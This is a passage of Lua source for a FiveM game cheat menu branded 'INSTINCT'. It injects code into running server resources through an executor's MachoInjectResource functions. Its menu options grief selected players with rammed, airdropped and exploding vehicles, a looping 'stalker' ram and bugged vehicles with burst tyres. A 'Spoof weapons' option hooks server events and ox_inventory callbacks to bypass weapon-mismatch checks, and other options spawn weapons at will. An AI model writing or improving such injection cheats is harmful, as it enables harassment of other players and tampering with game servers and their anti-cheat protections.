                                                SetVehicleForwardSpeed(veh, 80.0)
                                                SetVehicleEnginePowerMultiplier(veh, 100.0)
                                                SetVehicleEngineTorqueMultiplier(veh, 3.0)
                                                Wait(2000)
                                                DeleteEntity(veh)
                                            end
                                        end
                                    ]], targetPlayer))
                                    self:Notify("success", "INSTINCT", ("Vehicle ram launched at player %s - [%s]!"):format(GetPlayerName(GetPlayerFromServerId(targetPlayer)), targetPlayer), 3000)
                                else
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                end
                            end
                        },
                        {
                            type = "button",
                            label = "Spam Vehicle",
                            desc = "Spam Vehicle target random.",
                            onSelect = function()
                                local targetPlayer = nil
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayer = serverId
                                        break
                                    end
                                end

                                if targetPlayer then
                                    MachoInjectResource(targetRes, string.format([[
                                        local sid = %d
                                        local models = {"jugular", "sunrise1", "sultan", "neon"}
                                        
                                        Citizen.CreateThread(function()
                                            local targetPed = GetPlayerPed(GetPlayerFromServerId(sid))
                                            if not DoesEntityExist(targetPed) then return end

                                            for i = 1, 5 do
                                                local model = models[math.random(#models)]
                                                local hash = GetHashKey(model)

                                                RequestModel(hash)
                                                while not HasModelLoaded(hash) do Wait(0) end

                                                local coords = GetEntityCoords(targetPed)
                                                local velocity = GetEntityVelocity(targetPed)
                                                
                                                local pX = coords.x + (velocity.x * 0.3)
                                                local pY = coords.y + (velocity.y * 0.3)
                                                local veh = CreateVehicle(hash, pX, pY, coords.z + 40.0, 0.0, true, true)
                                                
                                                if DoesEntityExist(veh) then
                                                    SetEntityAsMissionEntity(veh, true, true)
                                                    NetworkRegisterEntityAsNetworked(veh)
                                                    SetEntityRotation(veh, -90.0, 0.0, 0.0, 2, true)
                                                    SetEntityVelocity(veh, 0.0, 0.0, -150.0)
                                                    ApplyForceToEntity(veh, 0, 0.0, 0.0, -4000.0, 0.0, 0.0, 0.0, 0, false, true, true, false, true)

                                                    Citizen.CreateThread(function()
                                                        local spawnTime = GetGameTimer()
                                                        while DoesEntityExist(veh) do
                                                            Wait(50)
                                                            local speed = GetEntitySpeed(veh)
                                                            local age = GetGameTimer() - spawnTime
                                                            
                                                            if speed < 2.0 or age > 2000 then
                                                                Wait(200)
                                                                if DoesEntityExist(veh) then
                                                                    SetEntityCoords(veh, 0.0, 0.0, -100.0)
                                                                    DeleteEntity(veh)
                                                                end
                                                                break
                                                            end
                                                        end
                                                    end)
                                                end
                                                Wait(250)
                                            end
                                            SetModelAsNoLongerNeeded(hash)
                                        end)
                                    ]], targetPlayer))

                                    self:Notify("success", "INSTINCT", "Launching 15 kinetic rounds with auto-cleanup!", 3000)
                                else
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                end
                            end
                        },
                        { type = "scrollable", label = "Glitch Vehicle", scrollType = "onEnter", value = 1, values = {"jugular", "pounder", "sunrise1", "sultan", "neon"}, desc = 'This will glitch the selected player',
                            onSelect = function(value)
                                local targetPlayer = nil
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayer = serverId
                                        break
                                    end
                                end

                                if targetPlayer then
                                    local player = GetPlayerFromServerId(targetPlayer)
                                    if player == -1 or not DoesEntityExist(GetPlayerPed(player)) then
                                        self:Notify("error", "INSTINCT", "There was an error while trying to ram that player! (ERR:1)", 3000)
                                        CPlayers[targetPlayer] = nil
                                        INSTINCT:UpdateListMenu()
                                        return
                                    end

                                    MachoInjectResource(targetRes, string.format([[
                                        local targetServerId = %d
                                        local targetPlayer = GetPlayerFromServerId(targetServerId)
                                        if targetPlayer == -1 then return end
                                        
                                        local targetPed = GetPlayerPed(targetPlayer)
                                        if not DoesEntityExist(targetPed) then return end
                                        
                                        local targetCoords = GetEntityCoords(targetPed)
                                        local vehicleModel = joaat("%s")
                                        
                                        RequestModel(vehicleModel)
                                        while not HasModelLoaded(vehicleModel) do Wait(0) end
                                        
                                        local obj = CreateObject(vehicleModel, targetCoords.x, targetCoords.y, targetCoords.z, true, true, false)
                                        if not DoesEntityExist(obj) then return end
                                        NetworkRegisterEntityAsNetworked(obj)
                                        local netId = VehToNet(obj)
                                        SetNetworkIdExistsOnAllMachines(netId, true)
                                        SetNetworkIdCanMigrate(netId, true)
                                        Wait(500)
                                        AttachEntityToEntity(obj, targetPed, GetPedBoneIndex(targetPed, 0), 0.0, 0.0, 0.0, 0.0, 0.0, 0.0, false, false, false, false, 0, true)
                                        SetModelAsNoLongerNeeded(vehicleModel)
                                    ]], targetPlayer, value))
                                    self:Notify("success", "INSTINCT", ("Glitch vehicle at player %s - [%s]!"):format(GetPlayerName(GetPlayerFromServerId(targetPlayer)), targetPlayer), 3000)
                                else
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                end
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Vehicle Airdrop",
                            scrollType = "onEnter",
                            value = 1,
                            values = {"jugular", "sunrise1", "sultan", "neon"},
                            onSelect = function(value)
                                local targetPlayer = nil
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayer = serverId
                                        break
                                    end
                                end

                                if targetPlayer then
                                    MachoInjectResource(targetRes, string.format([[
                                        local sid = %d
                                        local modelName = "%s"
                                        local hash = GetHashKey(modelName)

                                        Citizen.CreateThread(function()
                                            local pIdx = GetPlayerFromServerId(sid)
                                            local targetPed = GetPlayerPed(pIdx)
                                            if not DoesEntityExist(targetPed) then return end

                                            RequestModel(hash)
                                            while not HasModelLoaded(hash) do Wait(0) end

                                            local currentPos = GetEntityCoords(targetPed)
                                            local velocity = GetEntityVelocity(targetPed)
                                            local predictX = currentPos.x + (velocity.x * 0.4)
                                            local predictY = currentPos.y + (velocity.y * 0.4)
                                            local predictZ = currentPos.z + (velocity.z * 0.4)
                                            local veh = CreateVehicle(hash, predictX, predictY, predictZ + 45.0, 0.0, true, true)
                                            
                                            if DoesEntityExist(veh) then
                                                local netId = NetworkGetNetworkIdFromEntity(veh)
                                                SetNetworkIdCanMigrate(netId, true)
                                                SetEntityAsMissionEntity(veh, true, true)
                                                NetworkRegisterEntityAsNetworked(veh)
                                                SetEntityRotation(veh, -90.0, 0.0, 0.0, 2, true)
                                                SetEntityVelocity(veh, 0.0, 0.0, -180.0) 
                                                ApplyForceToEntity(veh, 0, 0.0, 0.0, -3000.0, 0.0, 0.0, 0.0, 0, false, true, true, false, true)

                                                Citizen.CreateThread(function()
                                                    local timer = GetGameTimer()
                                                    while DoesEntityExist(veh) do
                                                        Wait(100)
                                                        local speed = GetEntitySpeed(veh)
                                                        if speed < 5.0 or (GetGameTimer() - timer) > 3000 then 
                                                            Wait(2000)
                                                            if DoesEntityExist(veh) then
                                                                DeleteEntity(veh)
                                                            end
                                                            break
                                                        end
                                                    end
                                                end)
                                            end
                                            SetModelAsNoLongerNeeded(hash)
                                        end)
                                    ]], targetPlayer, value))
                                    self:Notify("success", "INSTINCT", ("Vehicle airdrop at player %s - [%s]!"):format(GetPlayerName(GetPlayerFromServerId(targetPlayer)), targetPlayer), 3000)
                                else
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                end
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Vehicle Kill",
                            scrollType = "onEnter",
                            value = 1,
                            values = {
                                "adder", "blista", "sultan", "faggio", "bati", "pcj",
                                "vestra", "frogger2", "maverick", "buzzard", "cargobob", "t20", "comet",
                                "zentorno", "tampa", "nightshark", "kuruma", "buffalo", "massacro",
                                "ferrari", "comet2", "issi2", "vindicator", "baller", "baller2"
                            },
                            onSelect = function(value)
                                local targetPlayer = nil
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayer = serverId
                                        break
                                    end
                                end

                                if targetPlayer then
                                    local player = GetPlayerFromServerId(targetPlayer)
                                    if player == -1 or not DoesEntityExist(GetPlayerPed(player)) then
                                        self:Notify("error", "INSTINCT", "There was an error while trying to drop vehicle to player! (ERR:1)", 3000)
                                        CPlayers[targetPlayer] = nil
                                        INSTINCT:UpdateListMenu()
                                        return
                                    end

                                    MachoInjectResource2(0, targetRes, string.format([[
                                        Citizen.CreateThread(function()
                                            local targetId = %d
                                            local modelName = "%s"
                                            local function SpawnAndCrashAtTarget(targetId)
                                                local targetPlayer = GetPlayerFromServerId(targetId)
                                                if targetPlayer == -1 then
                                                    return
                                                end
                                                local targetPed = GetPlayerPed(targetPlayer)
                                                if not targetPed or targetPed == 0 then
                                                    return
                                                end
                                                local modelHash = GetHashKey(modelName)
                                                RequestModel(modelHash)
                                                local startWait = GetGameTimer()
                                                while not HasModelLoaded(modelHash) do
                                                    Citizen.Wait(10)
                                                    if GetGameTimer() - startWait > 5000 then
                                                        return
                                                    end
                                                end
                                                local headCoords = GetPedBoneCoords(targetPed, 31086, 0.0, 0.0, 0.3)
                                                local spawnCoords = vector3(headCoords.x, headCoords.y, headCoords.z + 10.0)
                                                local heading = GetEntityHeading(targetPed)
                                                local veh = CreateVehicle(modelHash, spawnCoords.x, spawnCoords.y, spawnCoords.z, heading, true, false)
                                                if veh == 0 then
                                                    SetModelAsNoLongerNeeded(modelHash)
                                                    return
                                                end
                                                SetEntityVisible(veh, false, 0)
                                                SetEntityInvincible(veh, false)
                                                SetVehicleDoorsLocked(veh, 1)
                                                SetEntityAsMissionEntity(veh, true, true)
                                                SetEntityVelocity(veh, 0.0, 0.0, -10.0)
                                                Citizen.CreateThread(function()
                                                    while true do
                                                        Citizen.Wait(100)
                                                        if IsEntityOnGround(veh) then
                                                            AddExplosion(GetEntityCoords(veh).x, GetEntityCoords(veh).y, GetEntityCoords(veh).z, 2, 10.0, true, false, 1.0)
                                                            DeleteEntity(veh)
                                                            break
                                                        end
                                                    end
                                                end)
                                                SetModelAsNoLongerNeeded(modelHash)
                                            end
                                            SpawnAndCrashAtTarget(targetId)
                                            Citizen.Wait(5000)
                                            SpawnAndCrashAtTarget(targetId)
                                        end)
                                    ]], targetPlayer, value))
                                    self:Notify("success", "INSTINCT", ("You executed vehicle kill to player %s - [%s]!"):format(GetPlayerName(GetPlayerFromServerId(targetPlayer)), targetPlayer), 3000)
                                else
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                end
                            end
                        },
                        { type = "divider", label = "Vehicle Troll Toggles" },
                        {
                            type = "checkbox",
                            label = "Bug Player Vehicle",
                            desc = "Bug player vehicle via target.",
                            checked = false,
                            onSelect = function(checked)
                                local targetId = nil
                                for serverId, isSelected in pairs(CPlayers) do
                                    if isSelected then
                                        targetId = tonumber(serverId)
                                        break
                                    end
                                end

                                if not targetId then
                                    self:Notify("error", "TITAN", "You must select a player to do this!", 3000)
                                    return
                                end

                                if checked then
                                    MachoInjectResource(targetSafeRes, string.format([[
                                        _G.VehBugActive = true
                                        _G.VehBugObjs = {}

                                        local targetSid = %d
                                        local model = joaat("xs_propintarena_speakers_01a")

                                        RequestModel(model)
                                        while not HasModelLoaded(model) do Wait(0) end

                                        CreateThread(function()
                                            local rot = 0
                                            while _G.VehBugActive do
                                                local pId = GetPlayerFromServerId(targetSid)
                                                local targetPed = GetPlayerPed(pId)
                                                local veh = GetVehiclePedIsIn(targetPed, false)
                                                
                                                if veh ~= 0 then
                                                    if #_G.VehBugObjs < 4 then
                                                        local offsets = {
                                                            vector3(2.0, 0, 0), vector3(-2.0, 0, 0),
                                                            vector3(0, 2.0, 0), vector3(0, -2.0, 0)
                                                        }
                                                        for _, off in ipairs(offsets) do
                                                            local obj = CreateObject(model, GetEntityCoords(veh), true, true, false)
                                                            SetEntityVisible(obj, false, false)
                                                            SetEntityCollision(obj, true, true)
                                                            table.insert(_G.VehBugObjs, {ent = obj, off = off})
                                                        end
                                                    end

                                                    rot = (rot + 120) %% 360
                                                    for _, data in ipairs(_G.VehBugObjs) do
                                                        if DoesEntityExist(data.ent) then
                                                            local worldPos = GetOffsetFromEntityInWorldCoords(veh, data.off.x, data.off.y, 0.0)
                                                            SetEntityCoordsNoOffset(data.ent, worldPos.x, worldPos.y, worldPos.z, false, false, false)
                                                            SetEntityRotation(data.ent, rot, rot, rot, 2, true)
                                                            ApplyForceToEntity(veh, 1, 0.0, 0.0, 2.5, 0.0, 0.0, 0.0, 0, true, true, true, false, true)
                                                        end
                                                    end
                                                else
                                                    for i, data in ipairs(_G.VehBugObjs) do
                                                        if DoesEntityExist(data.ent) then DeleteEntity(data.ent) end
                                                    end
                                                    _G.VehBugObjs = {}
                                                end
                                                Wait(0)
                                            end
                                        end)
                                    ]], targetId))
                                    self:Notify("success", "INSTINCT", ("Vehicle Bug to player %s - [%s]!"):format(GetPlayerName(GetPlayerFromServerId(targetPlayer)), targetPlayer), 3000)
                                else
                                    MachoInjectResource(targetSafeRes, [[
                                        _G.VehBugActive = false
                                        if _G.VehBugObjs then
                                            for _, data in ipairs(_G.VehBugObjs) do
                                                if DoesEntityExist(data.ent) then DeleteEntity(data.ent) end
                                            end
                                        end
                                        _G.VehBugObjs = nil
                                    ]])
                                    self:Notify("info", "TITAN", "Vehicle Bug Remove", 3000)
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Bug Player Vehicle V2",
                            desc = "Driver in a bouncing, uncontrollable wreck.",
                            checked = false,
                            onSelect = function(checked)
                                local targetId = nil
                                for serverId, isSelected in pairs(CPlayers) do
                                    if isSelected then
                                        targetId = tonumber(serverId)
                                        break
                                    end
                                end

                                if not targetId then
                                    self:Notify("error", "TITAN", "You must select a player to do this!", 3000)
                                    return
                                end

                                if checked then
                                    MachoInjectResource(targetSafeRes, string.format([[
                                        _G.VehBugActive = true
                                        _G.VehBugObjs = {}

                                        local targetSid = %d
                                        local model = joaat("xs_propintarena_speakers_01a")

                                        RequestModel(model)
                                        while not HasModelLoaded(model) do Wait(0) end

                                        CreateThread(function()
                                            local rot = 0
                                            while _G.VehBugActive do
                                                local pId = GetPlayerFromServerId(targetSid)
                                                local targetPed = GetPlayerPed(pId)
                                                local veh = GetVehiclePedIsIn(targetPed, false)
                                                
                                                if veh ~= 0 then
                                                    for i = 0, 7 do
                                                        if not IsVehicleTyreBurst(veh, i, true) then
                                                            SetVehicleTyreBurst(veh, i, true, 1000.0)
                                                        end
                                                    end

                                                    if #_G.VehBugObjs < 4 then
                                                        local offsets = {
                                                            vector3(2.0, 0, 0), vector3(-2.0, 0, 0),
                                                            vector3(0, 2.0, 0), vector3(0, -2.0, 0)
                                                        }
                                                        for _, off in ipairs(offsets) do
                                                            local obj = CreateObject(model, GetEntityCoords(veh), true, true, false)
                                                            SetEntityVisible(obj, false, false)
                                                            SetEntityCollision(obj, true, true)
                                                            table.insert(_G.VehBugObjs, {ent = obj, off = off})
                                                        end
                                                    end

                                                    rot = (rot + 120) %% 360
                                                    for _, data in ipairs(_G.VehBugObjs) do
                                                        if DoesEntityExist(data.ent) then
                                                            local worldPos = GetOffsetFromEntityInWorldCoords(veh, data.off.x, data.off.y, 0.0)
                                                            SetEntityCoordsNoOffset(data.ent, worldPos.x, worldPos.y, worldPos.z, false, false, false)
                                                            SetEntityRotation(data.ent, rot, rot, rot, 2, true)
                                                            ApplyForceToEntity(veh, 1, 0.0, 0.0, 3.0, 0.0, 0.0, 0.0, 0, true, true, true, false, true)
                                                        end
                                                    end
                                                else
                                                    for i, data in ipairs(_G.VehBugObjs) do
                                                        if DoesEntityExist(data.ent) then DeleteEntity(data.ent) end
                                                    end
                                                    _G.VehBugObjs = {}
                                                end
                                                Wait(0)
                                            end
                                        end)
                                    ]], targetId))
                                    self:Notify("success", "INSTINCT", ("Vehicle Bug V2 to player %s - [%s]!"):format(GetPlayerName(GetPlayerFromServerId(targetPlayer)), targetPlayer), 3000)
                                else
                                    MachoInjectResource(targetSafeRes, [[
                                        _G.VehBugActive = false
                                        if _G.VehBugObjs then
                                            for _, data in ipairs(_G.VehBugObjs) do
                                                if DoesEntityExist(data.ent) then DeleteEntity(data.ent) end
                                            end
                                        end
                                        _G.VehBugObjs = nil
                                    ]])
                                    self:Notify("info", "TITAN", "Vehicle Bug Removed", 3000)
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Stalker Ram Loop",
                            checked = false,
                            desc = "One persistent vehicle that glued-rams the target constantly.",
                            onSelect = function(checked)
                                if checked then
                                    local targetPlayer = nil
                                    for serverId, isChecked in pairs(CPlayers) do
                                        if isChecked then targetPlayer = serverId break end
                                    end

                                    if targetPlayer then
                                        _G.StalkerLoopActive = true
                                        MachoInjectResource(targetRes, string.format([[
                                            local targetId = %d
                                            _G.StalkerLoopActive = true

                                            Citizen.CreateThread(function()
                                                local model = GetHashKey("sultan")
                                                RequestModel(model)
                                                while not HasModelLoaded(model) do Citizen.Wait(0) end

                                                local stalkerVeh = nil

                                                while _G.StalkerLoopActive do
                                                    Citizen.Wait(0) -- Frame-perfect loop
                                                    
                                                    local player = GetPlayerFromServerId(targetId)
                                                    if player ~= -1 then
                                                        local targetPed = GetPlayerPed(player)
                                                        
                                                        if DoesEntityExist(targetPed) then
                                                            if not stalkerVeh or not DoesEntityExist(stalkerVeh) then
                                                                local spawnPos = GetEntityCoords(targetPed)
                                                                stalkerVeh = CreateVehicle(model, spawnPos.x, spawnPos.y, spawnPos.z - 5.0, 0.0, true, true)
                                                                NetworkRegisterEntityAsNetworked(stalkerVeh)
                                                                local netId1 = NetworkGetNetworkIdFromEntity(stalkerVeh)
                                                                SetNetworkIdCanMigrate(netId1, false)
                                                                NetworkSetEntityVisibleToNetwork(stalkerVeh, true)
                                                                SetEntityInvincible(stalkerVeh, true)
                                                                SetEntityAlpha(stalkerVeh, 200, false)
                                                            end

                                                            local playerPos = GetEntityCoords(targetPed)
                                                            local behindPos = GetOffsetFromEntityInWorldCoords(targetPed, 0.0, -1.0, 0.1)
                                                            
                                                            local dist = #(playerPos - GetEntityCoords(stalkerVeh))
                                                            if dist > 2.0 then
                                                                SetEntityCoordsNoOffset(stalkerVeh, behindPos.x, behindPos.y, behindPos.z, false, false, false)
                                                                SetEntityHeading(stalkerVeh, GetEntityHeading(targetPed))
                                                            end

                                                            NetworkRequestControlOfEntity(stalkerVeh)
                                                            SetVehicleForwardSpeed(stalkerVeh, 150.0) 
                                                        else
                                                            _G.StalkerLoopActive = false
                                                        end
                                                    else
                                                        Citizen.Wait(500)
                                                    end
                                                end

                                                if DoesEntityExist(stalkerVeh) then DeleteEntity(stalkerVeh) end
                                            end)
                                        ]], targetPlayer))

                                        self:Notify("success", "INSTINCT", "Stalker Ram Loop Started!", 3000)
                                    else
                                        self:Notify("error", "INSTINCT", "Select a player first!", 3000)
                                    end
                                else
                                    MachoInjectResource(targetRes, "_G.StalkerLoopActive = false")
                                    self:Notify("info", "INSTINCT", "Stalker Ram Loop Stopped", 3000)
                                end
                            end
                        },
                        {
                            type = "checkbox",
                            label = "Black Hole",
                            checked = false,
                            desc = 'Attracts all nearby vehicles to the selected player.',
                            onSelect = function(checked)
                                local targetPlayer = nil
                                for serverId, isChecked in pairs(CPlayers) do
                                    if isChecked then
                                        targetPlayer = serverId
                                        break
                                    end
                                end

                                if checked and not targetPlayer then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return false
                                end

                                self:ToggleBlackHole(checked, targetPlayer)
                            end
                        },
                    }
                },
            }
        },
        {
            icon = "ph-bold ph-rocket-launch",
            label = "Weapon Options",
            type = "subMenu",
            categories = {
                {
                    label = "Spawner",
                    tabs = {
                        { type = "checkbox", label = "Spoof weapons", desc = "This will spoof weapons spawn.", checked = false,
                            onSelect = function(checked)
                                if checked then
                                    local code = [[
                                        _G.originalTriggerServerEvent = _G.TriggerServerEvent
                                        _G.originalGetConvarInt = _G.GetConvarInt
                                        _G.originalAwait = lib and lib.callback and lib.callback.await

                                        _G.TriggerServerEvent = function(eventName, ...)
                                            if eventName == "ox_inventory:usedItemInternal" then
                                                return originalTriggerServerEvent(eventName, ...)
                                            end
                                            return originalTriggerServerEvent(eventName, ...)
                                        end

                                        _G.GetConvarInt = function(convar, default)
                                            if convar == "inventory:weaponmismatch" then
                                                return 0
                                            end
                                            return originalGetConvarInt(convar, default)
                                        end

                                        if lib and lib.callback then
                                            lib.callback.await = function(eventName, timeout, ...)
                                                if eventName == "ox_inventory:useItem" then
                                                    local args = {...}
                                                    local itemName = args[1]
                                                    local slot = args[2]
                                                    if slot and PlayerData and PlayerData.inventory and PlayerData.inventory[slot] and PlayerData.inventory[slot].name == itemName then
                                                        return originalAwait(eventName, timeout, ...)
                                                    end
                                                    return true
                                                end
                                                return originalAwait(eventName, timeout, ...)
                                            end
                                        end
                                    ]]

                                    -- MachoResourceStop("ox_inventory")
                                    MachoInjectResource2(3, "ox_inventory", code)
                                    self:Notify("error", "INSTINCT", "Spoof Weapons Enabled.", 5000)
                                else
                                    local code = [[
                                        if _G.originalTriggerServerEvent then
                                            _G.TriggerServerEvent = _G.originalTriggerServerEvent
                                        end
                                        if _G.originalGetConvarInt then
                                            _G.GetConvarInt = _G.originalGetConvarInt
                                        end
                                        if lib and lib.callback and _G.originalAwait then
                                            lib.callback.await = _G.originalAwait
                                        end
                                    ]]

                                    -- MachoResourceStart("ox_inventory")
                                    MachoInjectResource2(3, "ox_inventory", code)
                                    self:Notify("error", "INSTINCT", "Spoof Weapons Disabled.", 5000)
                                end
                            end
                        },
                        { type = "button", label = "Give Weapon",
                            onSelect = function()
                                KeyboardInput("Weapon Name", "WEAPON_", function(val)
                                    if val and val ~= "" then
                                        self:SpawnSelectedWeapon(val)
                                    end
                                end, "typeable")
                            end
                        },
                        { type = "button", label = "Give All Weapons",
                            onSelect = function()
                                self:GiveAllWeapons()
                            end
                        },
                        { type = "button", label = "Remove All Weapons",
                            onSelect = function()
                                local ped = PlayerPedId()
                                executeCode('any', string.format([[
                                    local ped = %d
                                    local bp = setmetatable({}, {
                                        __index = function(_, k)
                                            local v = _G[k]
                                            return type(v) == "function" and function(...) return v(...) end or v
                                        end
                                    })
                                    bp.RemoveAllPedWeapons(ped, true)
                                ]], ped))
                            end
                        },
                        { type = "divider", label = "All Weapons" },
                        { type = "scrollable", label = "Melee", scrollType = "onEnter", value = 1, values = self:BuildMenuFromWeaponList({ "weapon_unarmed", "weapon_knife", "weapon_dagger", "weapon_bat", "weapon_bottle", "weapon_crowbar", "weapon_golfclub", "weapon_hammer", "weapon_hatchet", "weapon_machete", "weapon_switchblade", "weapon_nightstick", "weapon_wrench" }),
                            onSelect = function(value) self:SpawnSelectedWeapon(self:GetWeaponModelFromLabel(value)) end
                        },
                        { type = "scrollable", label = "Handguns", scrollType = "onEnter", value = 1, values = self:BuildMenuFromWeaponList({ "weapon_pistol", "weapon_pistol_mk2", "weapon_combatpistol", "weapon_appistol", "weapon_stungun", "weapon_pistol50", "weapon_snspistol", "weapon_heavypistol", "weapon_vintagepistol", "weapon_flaregun" }),
                            onSelect = function(value) self:SpawnSelectedWeapon(self:GetWeaponModelFromLabel(value)) end
                        },
                        { type = "scrollable", label = "SMGs", scrollType = "onEnter", value = 1, values = self:BuildMenuFromWeaponList({ "weapon_microsmg", "weapon_smg", "weapon_smg_mk2", "weapon_assaultsmg", "weapon_machinepistol", "weapon_minismg", "weapon_combatpdw" }),
                            onSelect = function(value) self:SpawnSelectedWeapon(self:GetWeaponModelFromLabel(value)) end
                        },
                        { type = "scrollable", label = "Rifles", scrollType = "onEnter", value = 1, values = self:BuildMenuFromWeaponList({ "weapon_assaultrifle", "weapon_assaultrifle_mk2", "weapon_carbinerifle", "weapon_carbinerifle_mk2", "weapon_advancedrifle", "weapon_specialcarbine", "weapon_bullpuprifle", "weapon_gusenberg", "weapon_compactrifle", "weapon_bullpuprifle_mk2", "weapon_marksmanrifle" }),
                            onSelect = function(value) self:SpawnSelectedWeapon(self:GetWeaponModelFromLabel(value)) end
                        },
                        { type = "scrollable", label = "Shotguns", scrollType = "onEnter", value = 1, values = self:BuildMenuFromWeaponList({ "weapon_pumpshotgun", "weapon_pumpshotgun_mk2", "weapon_sawnoffshotgun", "weapon_assaultshotgun", "weapon_bullpupshotgun", "weapon_heavyshotgun", "weapon_autoshotgun" }),
                            onSelect = function(value) self:SpawnSelectedWeapon(self:GetWeaponModelFromLabel(value)) end
                        },
                        { type = "scrollable", label = "Snipers", scrollType = "onEnter", value = 1, values = self:BuildMenuFromWeaponList({ "weapon_sniperrifle", "weapon_heavysniper", "weapon_heavysniper_mk2", "weapon_marksmanrifle", "weapon_marksmanrifle_mk2" }),
                            onSelect = function(value) self:SpawnSelectedWeapon(self:GetWeaponModelFromLabel(value)) end
                        },
                        { type = "scrollable", label = "Explosives", scrollType = "onEnter", value = 1, values = self:BuildMenuFromWeaponList({ "weapon_grenade", "weapon_stickybomb", "weapon_molotov", "weapon_pipebomb", "weapon_proxmine", "weapon_rpg", "weapon_grenadelauncher", "weapon_rpg", "weapon_minigun", "weapon_firework" }),
                            onSelect = function(value) self:SpawnSelectedWeapon(self:GetWeaponModelFromLabel(value)) end
                        },
                        { type = "scrollable", label = "Heavy", scrollType = "onEnter", value = 1, values = self:BuildMenuFromWeaponList({ "weapon_mg", "weapon_combatmg", "weapon_gusenberg", "weapon_minigun", "weapon_grenadelauncher", "weapon_railgun", "weapon_hominglauncher", "weapon_compactlauncher" }),
                            onSelect = function(value) self:SpawnSelectedWeapon(self:GetWeaponModelFromLabel(value)) end
                        },
                        { type = "scrollable", label = "Throwables", scrollType = "onEnter", value = 1, values = self:BuildMenuFromWeaponList({ "weapon_ball", "weapon_flare", "weapon_smokegrenade", "weapon_bzgas", "weapon_petrolcan" }),
                            onSelect = function(value) self:SpawnSelectedWeapon(self:GetWeaponModelFromLabel(value)) end
                        }
                    }
                },
                {
                    label = "Combat",
                    tabs = {
                        { icon = "", type = "scrollable", value = 1, values = { "Suppressor", "Magazine", "Flashlight", "Scopes", "Grip"}, label = "Attachments",
                            onSelect = function(value)
                                if value == "Suppressor" then
                                    MachoInjectResourceRaw("ox_inventory", [[
                                        local ped = PlayerPedId()
                                        local currentWep = GetSelectedPedWeapon(ped)
                                        local components = {0x65EA7EBB, 0x837445AA, 0xA73D4664, 0xC304849A, 0xE608B35E, 0xC6654D78, 0x448892A, 0x3CC6BD52}
                                        for _, comp in ipairs(components) do 
                                            if DoesWeaponTakeWeaponComponent(currentWep, comp) then
                                                GiveWeaponComponentToPed(ped, currentWep, comp) 
                                            end
                                        end
                                    ]])
                                elseif value == "Magazine" then
                                    MachoInjectResourceRaw("ox_inventory", [[
                                        local ped = PlayerPedId()
                                        local currentWep = GetSelectedPedWeapon(ped)
                                        local components = {0xED265A1C, 0xD67B4F2D, 0x249A17D5, 0xD9D3AC92, 0x7B0033B3, 0x64F9C62B, 0xCE8C0772, 0x5ED6C128, 0x33BA12E8, 0x81786CA9, 0x10E6BA2B, 0x350966FB, 0xBB46E417, 0x937ED0B7, 0xB9835B2E, 0xB92C6979, 0x334A5203, 0x82158B86, 0xB16A3CD}
                                        for _, comp in ipairs(components) do 
                                            if DoesWeaponTakeWeaponComponent(currentWep, comp) then
                                                GiveWeaponComponentToPed(ped, currentWep, comp) 
                                            end
                                        end
                                    ]])
                                elseif value == "Flashlight" then
                                    MachoInjectResourceRaw("ox_inventory", [[
                                        local ped = PlayerPedId()
                                        local currentWep = GetSelectedPedWeapon(ped)
                                        local flashlights = {0x7BC4CD10, 0x43FD5F0E, 0xC7AE6C97, 0xA196D98C}
                                        for _, comp in ipairs(flashlights) do 
                                            if DoesWeaponTakeWeaponComponent(currentWep, comp) then
                                                GiveWeaponComponentToPed(ped, currentWep, comp) 
                                            end
                                        end
                                    ]])
                                elseif value == "Scopes" then
                                    MachoInjectResourceRaw("ox_inventory", [[
                                        local ped = PlayerPedId()
                                        local currentWep = GetSelectedPedWeapon(ped)
                                        local scopes = {
                                            0xC2CC3929, 0x9D2FBA71, 0xA27457FC, 0x5F333923, 
                                            0xC16479C7, 0x3CC6BD52, 0x1621AD14, 0x435976C4
                                        }
                                        for _, comp in ipairs(scopes) do 
                                            if DoesWeaponTakeWeaponComponent(currentWep, comp) then
                                                GiveWeaponComponentToPed(ped, currentWep, comp) 
                                            end
                                        end
                                    ]])
                                elseif value == "Grip" then
                                    MachoInjectResourceRaw("ox_inventory", [[
                                        local ped = PlayerPedId()
                                        local currentWep = GetSelectedPedWeapon(ped)
                                        local grips = {0xC7086851, 0xE5264706}
                                        for _, comp in ipairs(grips) do 
                                            if DoesWeaponTakeWeaponComponent(currentWep, comp) then
                                                GiveWeaponComponentToPed(ped, currentWep, comp) 
                                            end
                                        end
                                    ]])
                                end
                            end
                        },
                        {
                            icon = "",
                            type = "scrollable",
                            value = 1,
                            values = { "Suppressor", "Magazine", "Flashlight", "Scopes", "Grip"},
                            label = "Remove",
                            onSelect = function(value)
                                if value == "Suppressor" then
                                    MachoInjectResourceRaw("ox_inventory", [[
                                        local ped = PlayerPedId()
                                        local currentWep = GetSelectedPedWeapon(ped)
                                        local components = {0x65EA7EBB, 0x837445AA, 0xA73D4664, 0xC304849A, 0xE608B35E, 0xC6654D78, 0x448892A, 0x3CC6BD52}
                                        for _, comp in ipairs(components) do 
                                            if HasPedGotWeaponComponent(ped, currentWep, comp) then
                                                RemoveWeaponComponentFromPed(ped, currentWep, comp) 
                                            end
                                        end
                                    ]])
                                elseif value == "Magazine" then
                                    MachoInjectResourceRaw("ox_inventory", [[
                                        local ped = PlayerPedId()
                                        local currentWep = GetSelectedPedWeapon(ped)
